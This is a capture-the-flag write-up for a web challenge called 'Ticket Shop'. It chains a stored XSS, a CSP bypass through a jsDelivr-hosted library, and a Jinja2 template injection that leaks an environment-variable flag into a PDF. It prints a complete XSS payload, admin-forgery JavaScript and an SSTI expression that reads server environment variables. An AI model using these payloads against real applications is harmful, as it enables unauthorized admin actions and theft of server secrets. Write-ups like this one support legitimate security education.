<div align="center">
  <h1>🎟️ Ticket Shop</h1>
  <p><i>A deep dive into chained vulnerabilities: XSS to SSTI bypassing CSP.</i></p>
  
  ![Category](https://img.shields.io/badge/Category-Web-blue?style=for-the-badge)
  ![Vulnerability](https://img.shields.io/badge/Vulnerability-XSS-red?style=for-the-badge)
  ![Vulnerability](https://img.shields.io/badge/Vulnerability-SSTI-red?style=for-the-badge)
  ![Vulnerability](https://img.shields.io/badge/Vulnerability-CSP_Bypass-orange?style=for-the-badge)
</div>

---

## 📖 Introduction

Welcome to the comprehensive and educational write-up for the **Ticket Shop** challenge from the **Kybersoutěž finále 2026**! 

> [!NOTE]  
> **Kybersoutěž** is the Czech national cybersecurity competition for students. This challenge perfectly demonstrates how multiple low-severity vulnerabilities can be chained together to achieve full server compromise (flag exfiltration).

## 🎯 The Goal

The flag is stored as a server-side environment variable (`FLAG`). The objective is to exfiltrate it by chaining a **Stored Cross-Site Scripting (XSS)** vulnerability with a **Server-Side Template Injection (SSTI)** payload injected into a PDF ticket template.

### ⛓️ Attack Chain

Here is a visual representation of the attack flow:

```mermaid
graph TD
    A[Attacker injects XSS in Credit Request] -->|Stored Payload| B[Admin Bot visits Credit Requests]
    B --> C{XSS Payload Executes}
    C -->|1. Create| D[Malicious PDF Template with SSTI]
    C -->|2. Create| E[New Event using Template]
    E --> F[Attacker buys ticket for New Event]
    F --> G[Server renders PDF ticket]
    G --> H((SSTI triggers & leaks FLAG in PDF))
    
    style A fill:#f9f,stroke:#333,stroke-width:2px
    style H fill:#ff9999,stroke:#333,stroke-width:4px
```

## 🏗️ Infrastructure & Reconnaissance

The challenge uses `docker-compose`. There is a web application and an admin bot that simulates an administrator periodically checking the site.

```yaml
# docker-compose snippet
web:
    environment:
        ADMIN_PASSWORD: ${ADMIN_PASSWORD:-admin_secure_password_2026}
        FLAG: ${FLAG:-FLG{example_flag_for_development}}
```

> [!IMPORTANT]
> The presence of the `bot` service strongly hints that **Client-Side Attacks (XSS)** will be required to force the admin bot to perform actions on our behalf.

---

## 🛠️ Vulnerability Analysis & Exploitation

### Step 1: Identifying the Entry Point (XSS)

After registering an account, users can deposit credit and leave a note. This note field is vulnerable to **Stored Cross-Site Scripting (XSS)**.

![Ticket shop account page](assets/ticket-shop-1.png)

### Step 2: Understanding Admin Endpoints

By analyzing the source code, we find two critical admin-only endpoints:
1. `/templates/create`: Creates ticket templates from raw HTML.
2. `/events/create`: Creates events and assigns a ticket template.

> [!WARNING]  
> The `html_content` of a template is rendered server-side by **Jinja2** when a PDF ticket is generated. This is the **Server-Side Template Injection (SSTI)** vector! If we control the template, we control the server output.

### Step 3: Bypassing Content Security Policy (CSP)

The application implements a strict CSP that blocks inline scripts but allows `https://cdn.jsdelivr.net`.

```python
"script-src 'self' https://cdn.jsdelivr.net"
```

To bypass this quickly without hosting our own files on GitHub, we can use the `csp-bypass` library hosted on jsDelivr. This library evaluates JavaScript supplied in a `csp` attribute.

### Step 4: Crafting the Final Payload

We need the admin to:
1. Create a template reading the `FLAG` variable: `{{lipsum.__globals__['os'].environ.get('FLAG')}}`
2. Create an event linked to this template.

Here is the unminified JavaScript logic:
```javascript
var t = new FormData();
t.append('name', 'p');
t.append('html_content', `{{lipsum.__globals__['os'].environ.get('FLAG')}}`);
t.append('is_default', 'on');

fetch('/admin/templates/create', { method:'POST', body: t })
.then(r => r.text())
.then(h => {
    // Extract the new template ID
    var m = h.match(/templates\/(\d+)\/edit/);
    var id = m ? m[1] : '2';
    
    // Create event assigned to this template
    var e = new FormData();
    e.append('name', 'flagev');
    e.append('date', '2027-01-01');
    e.append('time', '12:00');
    e.append('description', 'x');
    e.append('location', 'x');
    e.append('ticket_price', '0');
    e.append('total_tickets', '999');
    e.append('is_published', 'on');
    e.append('template_id', id);
    fetch('/admin/events/create', { method:'POST', body: e })
})
```

**Injected HTML Payload (Stored XSS):**
```html
</td></tr></tbody></table>
<script src="https://cdn.jsdelivr.net/npm/csp-bypass@1.0.2/dist/sval-classic.min.js"></script>
<br csp="var t=new FormData();t.append('name','p');t.append('html_content',`{{lipsum.__globals__['os'].environ.get('FLAG')}}`);t.append('is_default','on');fetch('/admin/templates/create',{method:'POST',body:t}).then(r=>r.text()).then(h=>{var m=h.match(/templates\/(\d+)\/edit/);var id=m?m[1]:'2';var e=new FormData();e.append('name','flagev');e.append('date','2027-01-01');e.append('time','12:00');e.append('description','x');e.append('location','x');e.append('ticket_price','0');e.append('total_tickets','999');e.append('is_published','on');e.append('template_id',id);fetch('/admin/events/create',{method:'POST',body:e})})">
<table><tbody><tr><td>
```

---

## 🚀 Execution & Exfiltration

1. **Submit Payload:** The XSS payload is pasted into the credit request note.
   ![Credit request note field with payload](assets/ticket-shop-2.png)

2. **Trigger XSS:** The admin bot visits the page.
   ![Admin credit requests page](assets/ticket-shop-admin-1.png)

3. **Event Creation:** The malicious event `flagev` is created automatically.
   ![Events listing](assets/ticket-shop-3.png)

4. **Buy Ticket:** We buy a ticket for our new malicious event.
   <br>
   <img src="assets/ticket-shop-4.png" width="45%" style="display:inline-block;" />
   <img src="assets/ticket-shop-5.png" width="45%" style="display:inline-block;" />

5. **Capture the Flag:** Downloading the PDF ticket renders the SSTI payload, revealing the flag!
   ![PDF ticket containing the flag](assets/ticket-shop-8.png)

---
<div align="center">
  <i>Write-up crafted with 💻 and ☕</i>
</div>
